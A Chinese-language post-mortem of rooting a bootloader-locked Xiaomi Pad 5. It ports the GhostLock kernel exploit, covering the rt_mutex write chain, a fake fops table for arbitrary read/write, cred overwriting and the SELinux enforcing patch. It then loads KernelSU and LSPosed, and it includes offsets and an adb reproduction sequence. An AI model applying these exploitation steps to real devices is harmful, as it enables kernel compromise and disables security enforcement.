# 第三份：三场攻坚的完整复盘 —— GhostLock → KSU → LSPosed

> 读者：没有上下文的工程师 / 其他模型。目标：不仅知道"怎么做"，还知道**每一层到底卡在哪、怎么诊断出来的、为什么最终这么解**。
> 所有技术断言都标注了证据来源（源码行号 / dmesg 字符串 / 命令输出）。凡未验证的标 `[TODO]`。
> 目标机：Xiaomi Pad 5 `nabu` / MIUI on Android 13 / `4.14.180-perf-g98d7380da210` / arm64 / **bootloader 上锁**。

---

## 0. 三层关系（先建立心智模型）

```
第一场 GhostLock ──► 拿到 uid=0 进程 + 任意读写 + 关掉 SELinux 内核执法
        │                    （但没有"授权体系"，也没有 SELinux 域）
        ▼
第二场 KSU      ──► 把这些能力变成可管理、可授权、带 u:r:ksu:s0 域的 root
        │                    （但 KSU 的 boot 阶段永远不会自动跑，因为它是晚到的 LKM）
        ▼
第三场 LSPosed  ──► 在"晚到 root"这个约束下，把 Zygisk 注入进 zygote，跑起 LSPosed
```

一句话概括三场的共同敌人：**我们是在一个"已经启动完"的 Android 上，倒着把内核能力插进去。**
所有诡异问题的根源都在这里 —— 上游软件都假设自己在**开机早期**就存在。

---

# 第一场：攻克 GhostLock（CVE-2026-43499）

原 PoC 目标 RMX1991（realme X2），本机是 nabu。源码：`nabu-stage1.c`（3,398 行）。

## 1.1 漏洞本体：一条 4 步的内核写链

源码头部自述（`nabu-stage1.c:1-22`）：

```
1) PI-futex 死锁舞步造出悬垂 task->pi_blocked_on        （waiter 线程）
2) 32 位 adjtimex() -> compat_get_timex 的栈缓冲把伪造 rt_mutex_waiter
   精确盖回那个悬垂地址                                  （waiter_off = 0x18, 缓冲 0x80）
3) 消费者线程 sched_setattr 触发 rt_mutex_adjust_prio_chain
4) rt_mutex_dequeue(lock, waiter) 的 rb_erase 完成一次受控写
```

写原语的实际语义（这是理解后面一切的关键）：

```
*(target) = value ; 随后 *(value) = word0(=0)
```

即：**一次受控的"把 value 写到 target"，代价是 value 指向处会被写 0。**

### 为什么必须是 32 位进程

源码给了非常具体的理由（`nabu-stage1.c:10-12`）：

```
本机 futex_wait_requeue_pi 被内联进 do_futex，waiter 深度只有 0x190，
而所有 64 位可用的逐字节直拷栈缓冲都在 0x1b8..0x300（太深）或被 capable 挡住。
唯一落在窗口内的是 compat_get_timex（32 位的 tx32 @ sp+8 -> 深度 0x1a8）。
```

**结论**：`nabu-stage1` 必须是 32 位 ELF，用 `compat_get_timex` 的栈缓冲去覆盖那个悬垂的 waiter。这是"能打穿"和"打不穿"的分界线，不是可选项。

## 1.2 移植到 nabu 的四道坎

### 坎 1：靶点形状必须满足邻居全 NULL

第一个靶点是 `inet6_protos[IPPROTO_UDP]`（`nabu-stage1.c:13-16`）：

```
靶点: inet6_protos[IPPROTO_UDP]（neighbours 16/18/19 全 NULL，形状约束满足）
验证: 默认 --value 指向 inet6_protos[19](全0)，于是发包时 handler==NULL
      -> 确定性 NULL 调用（内核 oops/panic）= 写原语确实生效的铁证
```

这条"铁证"设计很关键：**先证明写的确是写**，再谈提权。用一次可控 oops 换取"原语存在"的确定性证据，比猜测堆状态可靠得多。

### 坎 2：KASLR

```
./stage1 --slide 0x...   # 指定 KASLR slide
./stage1                 # 尝试用 perf_event_open 自动泄露 slide
```

本机记录到的基址：`kimage_text_base = 0xffffff8008080000`（`nabu_offsets.json`）。

### 坎 3：rt_mutex 链走挂死（迭代次数最多的一关）

拿到写之后，机器**挂死**。真正的诊断在反汇编层面（`nabu-stage1.c:770-880` 的注释是一份排障日志）：

```
为什么真机 trace + 反汇编表明链走会先在 +0x308 做
  rb_erase_cached(&W.tree_entry, &L->waiters)      (= rt_mutex_dequeue)
...

为什么必须挪：第二十六轮真机已证明写能落地，但链走随后的 "owner 追加" 会挂死。
反汇编 rt_mutex_adjust_prio_chain（out\dis_apc2.txt）证据：
  BUG_ON(rt_mutex_top_waiter(L)->lock == L)
```

最终的三个约束与解法：

| 约束 | 违反后果 | 解法 |
|---|---|---|
| `rt_mutex_is_locked()` 必须为真，否则链走根本不进写 | 不出写 | `L->owner = &init_task`（真 task） |
| owner 追下去必须能安全退出 | `init_task->pi_blocked_on != NULL` → 打转挂死 | 用 `&init_task`，其 `pi_blocked_on == NULL`，安全退出 |
| `top_waiter->lock == L` 必须成立 | `BUG_ON` 直接 panic | 假 lock 放在缓冲 **偏移 0x60**，令 `P = B-0x38`，使 `P+0x38 == B` |

对照实验开关：`--aw-nowrite` 把 `pi_tree_entry` 设成 `RB_EMPTY`，**跳过那次写**，用来证明"挂死是写之后的链走导致，不是写本身"。

**方法论收获**：这一步不是靠猜，是靠"加对照臂 + 反汇编 + ramoops 事后取证"三点定位。任何"内核挂死"类问题都应该这样拆。

### 坎 4：从"一次写"到"稳定任意读写"

一次 `rb_erase` 写只能改一个指针，做不到读 cred。于是靶点连续换了三次（`nabu-stage1.c:165-220`）：

| 开关 | 靶点 | 用途 |
|---|---|---|
| `--aw-udp` | `inet6_protos[17]` | 用 perf 拿到的 R 构造任意写 |
| `--aw-pp` | `sysctl_perf_event_paranoid` | **用户态可读的 oracle**：写进去后自己 `cat` 就知道写成功没 |
| **`--aw-fops`** | `ashmem_misc.fops` | 最终方案：换成伪 fops 表，拿到完整读写 |

`--aw-fops` 的原理（`nabu-stage1.c:128-155`）：

```
用写原语把 ashmem_misc.fops 改成我们控制的伪 fops 表（0x78 字节）。
表内 .read/.write 指向【本机的 configfs 二进制属性接口】，它们尾部就是任意读写。
真 ashmem_fops = 0x182e030（伪表用完立刻还原回去）
ashmem_misc + 0x10（fops 字段）= 0x026fd778
FOPS_TABLE_SIZE = 0x78
```

拿到伪 fops 之后就有 `kern_read4()/kern_write()` 这类稳定读写原语（源码里大量 `kern_read4(fd, kb, cred + 0x00, &usage)`）。

**这一步是本场攻坚的转折点**：从"一次性、会崩的写"升级为"可反复调用、可校验的读写"，后面改 cred 才成为可能。

## 1.3 提权到 uid=0：就地改 cred 对象

结构偏移（`nabu-stage1.c:1357-1410`）：

```
task->real_cred 0x7f8 / task->cred 0x800 / task->comm 0x808 / task->tasks 0x550
cred->security  0x78   (-> struct task_security_struct: osid@0 sid@4)
struct cred: usage 0x00 | uid 0x04 | gid 0x08 | suid 0x0c | sgid 0x10
cred->cap_effective 0x38
```

策略（关键设计）：

```
【就地改 cred 对象本身。不动 task->cred / real_cred 指针】
=> real_cred 和 cred 指向同一对象，一次改动两边同时生效，且无需再写指针
```

为什么要这样？因为写指针要跨 cache line、要处理引用计数，风险高；而改同一个对象的 uid 字段只是普通内存写。

源码还加了两道保险：

1. **合法性自检**（`nabu-stage1.c:1848-1856`）：
   ```c
   kern_read4(fd, kb, cred + 0x00, &usage);
   if (usage == 0 || usage > 0x10000) { 拒绝写入 }   /* cred->usage 不合理 -> 地址不是 cred */
   ```
2. **指针自证**：读 `cred + 0x58`（`session_keyring`）取出内核堆指针，验证它确实是合法堆地址。这比"读出来像指针"强得多 —— 它是**语义自证**。

`cred->security` 里的 `osid/sid` 尝试写成 1（`SECINITSID_KERNEL`），但实测**会卡死**，源码把这条降级为 `--set-sid` 调试选项，正式路径不碰它，改用下面的办法关 SELinux。

## 1.4 关掉 SELinux：写 `selinux_state.enforcing`

```
OFF_SELINUX_STATE = 0x02a10d18     /* struct selinux_state; enforcing 字节地+0 成+1 */
```

`--permissive`：拿到 uid=0 之后把 SELinux 执法关掉（全放开）。

**这里埋下了第二场的坑**：直接写 `selinux_state.enforcing` 绕过了 `sel_write_enforce()`，导致 `/sys/fs/selinux/status` 那个共享页不刷新。当时看不出来，等 KSU 上场才炸（见 2.5）。

## 1.5 通道保持：为什么必须 park

`nabu-stage1` 不是"提权完就退出"的一次性工具，它**自己就是 root 通道**：

```sh
./stage1 --su '!ksu swap'      # 以 uid=0 执行命令（源码 1,672 行提到）
/data/local/tmp/su 'id'        # 包装器：exec nabu-stage1 --su "$*"
```

其它与通道相关的开关：

| 开关 | 作用 | 证据 |
|---|---|---|
| `--su "<cmd>"` | 以 uid=0 执行命令（本机 su 通道的基础） | `su.sh` 包装器 |
| `--grant <pid>` | **关闭通道前**把目标进程 cred 拉成 root | `nabu-stage1.c:964` |
| `--no-root` | 只验证任意读写，不碰 cred（排障用） | `:957` |
| `--leak-only` / `--oneshot` / `--force-consume` / `--no-pin` / `--dry` | 分阶段排障 | usage 串 `:2284-2300` |

`--grant` 的存在说明一个现实约束：**通道迟早会消失**（进程退出、被 kill、触发 OOM），所以要有一个"交接"动作把 root 固化到别的进程上。这也解释了为什么后面的方案是"用 KSU 接管"，而不是"一直靠 stage1"。

## 1.6 本场的验收证据

```
$ /data/local/tmp/su 'id'
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),1011(adb),1015(sdcard_rw),...
$ getenforce
Permissive
dmesg: sth414: ...（此时还没有，这是第二场的东西）
```

---

# 第二场：攻克 KSU（4.14 移植 + 权限移交）

目标：让 SukiSU-Ultra 管理器真正拿到 root，而不是"看起来装了但没权限"。

## 2.1 为什么要自己编 LKM

上游 KernelSU-Next 的 sys_call_table 钩子（`hook/syscall_table_hook.c`）基于 **4.17+ 的 syscall ABI**：表项是 `__arm64_sys_*`，参数统一 `const struct pt_regs *`。
本机 4.14 的 `sys_call_table[]` 直接指向 `sys_*()`，**每个表项原型都不同**，用户寄存器帧要从 `task_pt_regs(current)` 取。

所以移植不是"改个宏"，而是**重写一份 310 行的钩子**（`ksun-patch-remote/syscall_table_hook_414.c`）。

## 2.2 坎 1：六个钩子

| nr | 符号 | 为什么需要 |
|---|---|---|
| 221 | `execve` | su 路径改写（sucompat） |
| 281 | `execveat` | 新 bionic 的 `execve()` 实际走 `execveat(AT_FDCWD,…,0)`，只钩 221 会漏 |
| 48 | `faccessat` | `su` 可见性伪装 |
| 79 | `newfstatat` | 同上 |
| 147 | `setresuid` | 权限变更跟踪 |
| **142** | **`reboot`** | **KSU driver fd 握手 —— 见 2.4** |

## 2.3 坎 2：这份内核缺的符号

| 缺什么 | 影响 | 解法 | 代价 |
|---|---|---|---|
| `fsnotify_add_mark` / `fsnotify_init_mark` / `fsnotify_put_mark` … 共 6 个未导出 | `manager/pkg_observer.c` 编不过 / 装载 unresolved | 打 `KSU414_NO_FSNOTIFY` 补丁，`ksu_observer_init()/exit()` 改空实现 | 模块安装/卸载时管理器 appid 不再自动同步；靠 `throne_tracker.c` 的开机 `/data/app` 扫描兜底 |
| `selinux_status_update_policyload` | rules.c 里要用 | `ksu414_stubs.c` 的 `KSU414_FN` 运行时 `kallsyms_lookup_name` + trampoline，解析不到就静默跳过（软失败） | 无 —— 这种"软失败"设计让 LKM 在缺符号时仍能装载 |

补丁是幂等的 python 就地替换（`stage3.sh:9-47`）。

## 2.4 坎 3（最隐蔽）：`UAPI version mismatch: kernel=0, ksud=6`

### 症状

```
$ ksud feature list
Error: UAPI version mismatch: kernel=0, ksud=6. Please update KernelSU!
$ ksud module install xxx.zip   # 同样炸
```

同时 `dmesg` 里**已经**有 `6 syscalls hooked`（当时是 5 个）—— 说明 LKM 装载成功，只是"内核侧 uapi 报 0"。

### 诊断路径（这段是方法论，值得照抄）

1. **先怀疑版本号**：`KSU_VERSION_OVERRIDE=41068` 是不是没生效？→ 查 dmesg，版本号是对的。
2. **再怀疑 SELinux**：管理器进程被策略挡住，ioctl 被拒？→ `getenforce` 已 Permissive，但 `-22` 类的 `security_secctx_to_secid` 还在刷屏（见 2.6），先修策略。
3. **策略修好之后仍然报 kernel=0** → 说明**根本没人调用 ioctl**，问题在"fd 拿不到"，不在"ioctl 被拒"。
4. 回头读 KSU 源码：所有 ioctl 都需要 driver fd，而 userspace 拿 fd 的唯一通道是

```c
reboot(KSU_INSTALL_MAGIC1 /*0xDEADBEEF*/, KSU_INSTALL_MAGIC2 /*0xCAFEBABE*/, 0, &fd);
```

5. 检查钩子表：`221/281/48/79/147` —— **没有 142**。

### 根因与修复

`Error: UAPI version mismatch` 是一个**误导性错误信息**：它的真实含义是"ksud 拿不到 fd → `KSU_IOCTL_GET_INFO` 从未执行 → 内核返回 0"，而不是"版本号对不上"。

修复（`syscall_table_hook_414.c:169-178`）：

```c
int ksu_handle_sys_reboot(int magic1, int magic2, unsigned int cmd, void __user **arg);

static long ksu414_do_reboot(int magic1, int magic2, unsigned int cmd, void __user *arg)
{
    void __user *a = arg;
    ksu_handle_sys_reboot(magic1, magic2, cmd, &a);   /* 可能改写回复指针 */
    return orig_reboot(magic1, magic2, cmd, a);
}
```

修复后：

```
dmesg: sth414: patch syscall 142: 0xffffff91c10ed110 -> 0xffffffbd8d3d0540
dmesg: sth414: 6 syscalls hooked
$ ksud feature list
su_compat      ENABLED
kernel_umount  ENABLED
...
$ ksud module install /sdcard/xxx.zip    # 正常
```

**方法论收获**：当错误信息与事实矛盾时（"版本不匹配"但版本是对的），要立刻停止相信这条信息，转去追**数据通路**。这里"数据通路"就是 fd。

## 2.5 坎 4：`u:r:ksu:s0` 不存在 → `transive domain failed`

### 症状（两条成对出现，这是特征）

```
dmesg: security_secctx_to_secid u:r:ksu:s0 -> sid: 0, error: -22
dmesg: transive domain failed.
```

`-22` = `EINVAL`，含义：**内核策略里没有 `ksu` 这个 type**。于是 su 无法切换到目标域，管理器"没有权限"。

### 错误解法：`ksud sepolicy apply / patch`

第一反应是用 KSU 自己的命令。这条路**在本机不可用**：

- 它走内核内 `apply_kernelsu_rules()`，依赖 `policy_rwlock` / `policy_mutex` 等偏移
- 本移植的偏移与上游不一致 → 卡死或静默失败
- `ksud sepolicy check` 只做语法检查，不产生任何实际效果

### 正确解法：用户态 libsepol 重放

```sh
magiskpolicy --save /data/local/tmp/p.bin              # 往返回路自检（≈1.1 MB）
magiskpolicy --live --apply /data/local/tmp/gl-rules.txt
```

**为什么这个能成**：`magiskpolicy` 把**活策略** dump 出来 → 在用户态用 libsepol 改 → 再写回内核。全程**不读任何内核结构体**，所以内核版本差异、KASLR、结构体偏移错位统统不影响。这是"绕开偏移"而不是"猜对偏移"。

规则集来源（ghostlock-selinux 模块做的事，比手动更完整）：

```
rules-builtin.txt（3,313 B，ksu 域 + su 相关 allow）
+ 自动收集 /data/adb/modules/*/sepolicy.rule
```

实测：

```
pfd: rules assembled: builtin + 2 module file(s) = 91 lines, marker=gl_rule_5370db30…
pfd: magiskpolicy rc=0
Type ksu already exists                ← 幂等，重复打无害
target type nsfs does not exist        ← 本内核无 nsfs type，2 条 allow 被丢弃
policyvers=31
```

`nsfs` 那两条是 `allow zygote nsfs file { open read }`，NeoZygisk 需要，ZygiskNext 不需要 → 可以无视。

## 2.6 坎 5：status page 陈旧 —— "内核宽容、用户态仍拒绝，而且不打 AVC"

### 症状

`getenforce` 显示 Permissive、`AVC denied ... permissive=1` 也正常打印，但：
- 某些系统服务静默失败
- servicemanager 的 `addService` 抛**空** `SecurityException`（没有 AVC 日志可查，因为内核根本没拦）

### 根因（读到内核源码才定论）

`security/selinux/selinuxfs.c` 的 `sel_write_enforce()`：

```c
old_value = enforcing_enabled(state);
if (new_value != old_value) {          /* ← 只有变值才进来 */
    enforcing_set(state, new_value);
    ...
    selinux_status_update_setenforce(state, new_value);   /* 唯一刷新 shared page 的地方 */
}
```

`stage1 --permissive` 直接写 `selinux_state.enforcing`，**跳过了这个函数** → `selinux_status_page` 停在开机时的 `1` → libselinux 每个进程 mmap 这个页读 `avc_enforcing` → 用户态仍按 enforcing 拒绝。

### 实测数据

```
# 修复前
enforce 文件   = 0
status page 字 = 00000001 00000002 [00000001] 00000002 00000001
                                   ↑ enforcing 字节 = 1

$ setenforce 0        # 无效：值没变，直接 return
status page 字 = 00000001 00000002 [00000001] ...     ← 原位不动
```

### 修复：制造一次"真变值"

```sh
setenforce 1
setenforce 0
```

```
# 修复后
status page 字 = 00000001 00000006 [00000000] 00000002 00000001
                                   ↑ 0，sequence 2→6 证明 page 被真写
```

**前置条件（血的教训）**：su 必须已经在 `u:r:ksu:s0`，且策略里有 `allow ksu * * *`。
早期在 `shell` 域（无任何 allow 规则）执行 `setenforce 1` 之后：`setenforce 0`、`insmod`、`dmesg` 全部 EPERM，只能整机重启。

**与 GhostLock 的关系**：GhostLock 原方案用 `glproc avcenf <pid>` 直接改目标进程内存。本机不适用（那是 realme X2 的内核偏移，本机 glproc 输出 `already unknown`）。本机的等价修复就是上面两条 `setenforce`。

## 2.7 权限移交的验收

```
su -c 'id'                       → uid=0(root) ... context=u:r:ksu:s0
su -c 'lsmod | grep kernelsu'    → kernelsu 454656 0
su -c 'dmesg | grep sth414'      → sth414: 6 syscalls hooked
su -c 'dmesg | grep Crowning'    → Crowning manager: com.sukisu.ultra(uid=10244)
ksud feature list                → su_compat ENABLED / kernel_umount ENABLED
```

到这四条全绿，才算"权限移交给了 KSU"。**注意 `context=u:r:ksu:s0` 是唯一能证明"KSU 真的接管了"的字段** —— uid=0 从第一场起就有，不算数。

---

# 第三场：攻克 LSPosed（Zygisk 注入）

## 3.1 本场的根本矛盾

Zygisk 的注入方式：在 zygote 启动时把 `.so` 塞进进程，由 zygote fork 出的所有 app 继承。
而我们的 root/LSP 组件都是**开机之后**才就位的 → **当前 zygote 已经 fork 完 system_server 了**，注入必须靠"重启 zygote 让它重新来一遍"。

所有麻烦都从这句话派生。

## 3.2 坎 1：`zygiskd` 起不来

### 症状

```
setsid: exec ./bin/zygiskd: No such file or directory
$ znctl ...
Could not connect to service
```

### 根因（两个叠加）

1. `bin/zygiskd` 是**相对符号链接**：`bin/zygiskd -> ./zygiskd64`。相对链接的基准是"链接所在目录"，但 exec 时的相对路径基准是 **cwd**，所以 cwd 不对就找不到。
2. `post-fs-data.sh` 开头用 `MODDIR=${0%/*}` 推导模块目录。如果以 `sh post-fs-data.sh`（无斜杠）调用，`${0%/*}` 会退化成文件名本身 —— 于是 `cd` 到一个不存在的路径：

```
post-fs-data.sh[3]: cd: /data/adb/modules/zygisksu/post-fs-data.sh: Not a directory
```

### 解法（两条缺一不可）

```sh
cd /data/adb/modules/zygisksu
setsid sh /data/adb/modules/zygisksu/post-fs-data.sh </dev/null &   # 带斜杠的绝对路径
```

## 3.3 坎 2：`ksud post-fs-data` 卡死

`ksud post-fs-data` 会顺序执行各模块脚本，而 ZygiskNext 的 `post-fs-data.sh` 结尾是：

```sh
./bin/zygiskd daemon        # ← 阻塞，不返回
```

于是整个 ksud 卡住。**这不是 bug，是设计**：KSU 在真实场景里允许这个 daemon 占住 post-fs-data 阶段。

解法：绕开 ksud，自己 `setsid … &` 后台起，输出重定向到日志文件。

## 3.4 坎 3：第一次重启 zygote，框架挂了

### 当时做的（错误顺序）

```
起 zygiskd → 起 lspd → setprop ctl.restart zygote
```

结果：`init.svc.zygote=running`、`sys.boot_completed=1`，但 **`pidof system_server` 为空**，桌面黑屏。

### 复盘

`zygiskd` 当时并没有真正就绪（因为 3.2 的 cwd 问题），于是 zygote 重启后注入链断裂，system_server 起不来。

### 更糟的抢救：`stop; start`

想用"软重启框架"救回来，结果：

- `stop` **阻塞不返回**（脚本日志只记到 `[15:40:18] stop`，后面的 `start` 没跑到）
- 手动补 `su -c start`，同样阻塞（它在等所有服务就绪）
- 最终 `system_server` 仍未起来，只能整机重启

**结论：`stop/start` 不能当"软重启框架"用。** 唯一可用的是 `setprop ctl.restart zygote`，而且必须在 zygiskd 就绪之后。

### 二次成功的关键差异

第二次执行时，`zygiskd status` 先确认了 `root_status:✅KernelSU (41068)`，**然后**才重启 zygote。结果：

```
pidof system_server = 9041        ← 框架正常起来
zygote_states:2
zygote_state_0:1,0,8969,zygote,3,0        ← state=1 已注入
zygote_state_1:1,1,9092,zygote_secondary,3,0
```

这一条差异（就绪检查）被固化成了 `boot-lsp.sh` 里的 `exit 2` 硬保护：

```sh
if ! "$Z/bin/zygiskd64" status 2>&1 | grep -q 'root_status'; then
    log "ABORT: zygiskd not ready, skip zygote restart"
    exit 2        # 宁可不注入，也不要把框架搞挂
fi
```

## 3.5 坎 4：注入成功了，但管理器没装

### 症状

```
I LSPosed : ZygiskCompanion: welcome to LSPosed!     ← 注入 OK
I LSPosed : ZygiskCompanion: version v1.9.2 (7024)
I LSPosed Bridge : binder received
I LSPosedService : sent service to bridge
I LSPosed : skipped system server                    ← Android 12+ 默认，正常

I LSPosedService: manager is not installed
W lspd : ClassLoaderContext parent mismatch.
        (PCL[] | PCL[];PCL[/data/adb/modules/zygisk_lsposed/daemon.apk*3226595754])
```

### 根因

LSPosed 的"自动安装管理器"走 hidden API 路径，在宽容模式（`avc_enforcing` 已被我们改成 0）下这条路径的 classloader 校验被绕过或行为不一致，安装动作没完成。

### 解法

```sh
su -c 'pm install -r /data/adb/modules/zygisk_lsposed/manager.apk'
# Success
# package:org.lsposed.manager
```

管理器界面确认：**已激活 1.9.2 (7024) - Zygisk**，API 100，设备 `Xiaomi 21051182C`，系统 13 (API 33)，arm64-v8a。
`Dex 优化器包装: 不支持（SELinux 处于宽容模式）` 是宽容模式的必然代价，不影响 Hook。

## 3.6 本场的验收四件套

```
1) zygiskd status     zygote_states:2 / inject_state:1 / modules64:1,zygisk_lsposed / modules_with_issue:0
2) procs              zygote64 / zygote / zn-nsdaemon-zygote ×2 / system_server / lspd
3) logcat             ZygiskCompanion welcome + version + Bridge binder received
4) pm list packages   org.lsposed.manager
```

**特别说明 `skipped system server`**：这是 Android 12+ 的默认行为，不是失败。它意味着**依赖 system_server 的模块（GravityBox 一类）不会生效**，只能装 App 作用域的模块。测试 LSPosed 时如果误用系统级模块，会得出"LSPosed 坏了"的错误结论。

---

# 4. 三场攻坚的共同方法论

| 原则 | 具体体现 |
|---|---|
| **不要相信报错文字，追数据通路** | `UAPI version mismatch` 实为 fd 通道断裂；`transive domain failed` 实为策略缺 type |
| **每个结论都要一条硬证据** | 写原语用"确定性 oops"证明；策略用 `policyvers` + `grep ksu` 证明；注入用 `zygote_state:1` 证明；宽容用 status page 字节证明 |
| **加对照臂** | `--aw-nowrite` 跳过写、`--no-root` 不碰 cred、`disable-zygisk true` 关注入 —— 都是"把变量控制住" |
| **绕开不稳定依赖，而不是修它** | 不用 `ksud sepolicy apply`（内核偏移），改用 libsepol；不硬编码结构体偏移，改运行时解析 |
| **保护已验证的部分** | 就绪检查不过就不重启 zygote；`zygiskd` 该停机就停机，代价是重新走一遍 |
| **顺序就是正确性** | park→insmod→策略→enforce 修复；zygiskd→lspd→zygote 重启。顺序错了症状和根因相差十万八千里 |

---

# 5. 参数与偏移总表

## 5.1 GhostLock（`nabu-stage1`）

| 常量/开关 | 值 | 含义 |
|---|---|---|
| `OFF_INIT_TASK` | `0x0259cd80` | `&init_task`，用作假 waiter 的 owner |
| `OFF_SELINUX_STATE` | `0x02a10d18` | enforcing 字节 |
| `OFF_ASHEMEM_FOPS` | `0x182e030` | 真 `ashmem_fops`（用完还原） |
| `OFF_ASHEMEM_MISC_FOPS` | `0x026fd778` | `ashmem_misc + 0x10`，被改写的 fops 指针 |
| `FOPS_TABLE_SIZE` | `0x78` | 伪 fops 表大小 |
| `TASK_REAL_CRED_OFF` / `TASK_CRED_OFF` | `0x800` / `0x808` | 指向同一 cred 对象 |
| `CRED_SECURITY_OFF` | `0x78` | → `task_security_struct{osid@0, sid@4}` |
| `CRED_CAP_EFF_OFF` | `0x38` | `cap_effective` |
| `cred + 0x58` | — | `session_keyring`（指针自证） |
| waiter 相关 | `waiter_off=0x18`，缓冲 `0x80`，假 lock @ buf+0x60 | rt_mutex 形状约束 |
| `kimage_text_base` | `0xffffff8008080000` | 内核基址（KASLR 后） |

## 5.2 KSU

| 项 | 值 |
|---|---|
| 版本伪装 | `KSU_VERSION_OVERRIDE=41068`，tag `sukisu` |
| 钩子 | 221 / 281 / 48 / 79 / 147 / **142** |
| LKM 大小 / sha256 | 371,744 B / `f50d6fdacb8fb766b9c00cce7b576b1c680b3db5a4a2b99b2cbda5173421fe6d` |
| 关键魔数 | `KSU_INSTALL_MAGIC1=0xDEADBEEF`，`MAGIC2=0xCAFEBABE` |
| 策略文件 | `rules-builtin.txt` 3,313 B（= `gl-rules.txt`） |
| 实测规则行数 | 91 行（builtin + 2 个模块文件） |

## 5.3 LSPosed

| 组件 | 版本 | 门槛 |
|---|---|---|
| ZygiskNext | 1.5.2-864-a4a72ce | `MIN_KSU_VERSION=10940`，`MIN_KSUD_VERSION=11575` |
| LSPosed | v1.9.2 (7024)，API 100 | — |
| NeoZygisk（备选） | 2.4-289 | `MIN_KSUD_VERSION=11425`，`MAX_KSU_VERSION=30000`（对 41068 只告警） |
| ghostlock-selinux | v2.0 (versionCode 20) | 策略重放 + env 注入 |

---

# 6. 失败目录（精确日志 → 根因 → 处置）

| 日志/现象 | 根因 | 处置 |
|---|---|---|
| `UAPI version mismatch: kernel=0, ksud=6` | 缺 `__NR_reboot`(142) 钩子，ksud 无 driver fd，`GET_INFO` 未执行 | 补 142 → 重编 → 重载 |
| `security_secctx_to_secid … error: -22` + `transive domain failed.` | 策略无 `ksu` type | `magiskpolicy --live --apply` |
| `setenforce 0` 无效果、status page 仍是 1 | `sel_write_enforce()` 的 `if (new != old)` 分支没进 | `setenforce 1` 再 `setenforce 0` |
| `F DEBUG : Cause: seccomp prevented call to disallowed arm64 system call 142`，backtrace → `libksud.so … init_driver_fd` | 旧官方管理器 `me.weishu.kernelsu` 在 seccomp 下调 `reboot(142)` → SIGSYS | 卸载旧管理器 |
| `setsid: exec ./bin/zygiskd: No such file or directory`；`Could not connect to service` | 相对符号链接 + cwd 错误 | `cd` 模块目录 + 带斜杠路径 |
| `cd: …/post-fs-data.sh: Not a directory` | `sh post-fs-data.sh` 相对调用，`${0%/*}` 退化 | 用绝对路径 |
| `ksud post-fs-data` 卡死 | 模块脚本末尾阻塞式 `./bin/zygiskd daemon` | `setsid sh … &` 手动起 |
| zygote 重启后 `pidof system_server` 空 | zygiskd 未就绪，注入链断裂 | 就绪检查后再重启（`boot-lsp.sh` 已固化） |
| `stop; start` 之后框架彻底不回 | `stop` 阻塞 + `start` 不保证拉起 | 禁用此路径，整机重启 |
| `manager is not installed` + `ClassLoaderContext parent mismatch` | 自动安装被拦 | `pm install -r manager.apk` |
| `rmmod kernelsu` → `Try again` | 模块引用计数非 0 | 重启换 ko |
| `/sdcard` 下二进制 `Permission denied` | `/sdcard` noexec | 放 `/data/local/tmp` |
| `insmod` → `Operation not permitted` | SELinux 仍 Enforcing | 确认 park 用了 `--permissive` |
| `glproc avcenf` 输出 `already unknown` | glproc 是 RMX1991 专用内核偏移 | 改用 `setenforce 1;0` |

---

# 7. 完整复现序列

```sh
# ========== 第一场 ==========
adb push nabu-stage1 su.sh park.sh /data/local/tmp/
adb push kernelsu.ko /data/local/tmp/
adb shell "chmod 755 /data/local/tmp/nabu-stage1 /data/local/tmp/su.sh /data/local/tmp/park.sh"
adb install -r SukiSU_v4.2.1-r2_41068.apk
# park（脱离 adb 会话）
#   PC: Start-Process adb -ArgumentList "shell","sh /data/local/tmp/park.sh"
adb shell "pgrep -f nabu-stage1"
adb shell "/data/local/tmp/su 'id'"                       # uid=0

# ========== 第二场 ==========
adb shell "/data/local/tmp/su 'insmod /data/local/tmp/kernelsu.ko allow_shell=1'"
adb shell "su -c 'sh /data/local/tmp/boot-root.sh'"       # 策略 + status page + 6 项验证
#   ↳ 通过标准：getenforce=Permissive，status page 第 3 字=00000000，context=u:r:ksu:s0
#   ↳ dmesg 必须看到 sth414: 6 syscalls hooked

# ========== 第三场 ==========
adb shell "su -c 'sh /data/local/tmp/boot-lsp.sh'"        # zygiskd → lspd → 重启 zygote
sleep 45
adb shell "su -c 'sh /data/local/tmp/check-lsp.sh'"
adb shell "su -c 'pm install -r /data/adb/modules/zygisk_lsposed/manager.apk'"
adb shell "am start -n org.lsposed.manager/.ui.activity.MainActivity"
```

---

# 8. 未验证 / TODO（不要当成结论用）

- `[TODO]` `--unlock-flag`、`--T 0xADDR`、`--force-consume` 的确切语义（源码有开关，未逐一实测）。
- `[TODO]` `cred->security` 的 `osid/sid=1` 路径会卡死，原因未最终定位（推测与 SELinux AVC 递归有关）。
- `[TODO]` `glproc avcenf` 在 nabu 上不可用；若要实现"逐进程修 `avc_enforcing`"，需自研扫描器。
- `[TODO]` `ksud soft-reboot` 在本机不可靠（静默拒绝或硬冻结），GhostLock README 也如此记载。
- `[TODO]` NeoZygisk + Vector 组合未测；当前 ZygiskNext + LSPosed 1.9.2 已工作。
- `[TODO]` 无 `rmmod` 支持：换 ko 必须重启。
- `[TODO]` 本移植未处理 KSU 的 `kernel_umount` 与 NeoZygisk 自带 unmount 的重叠。
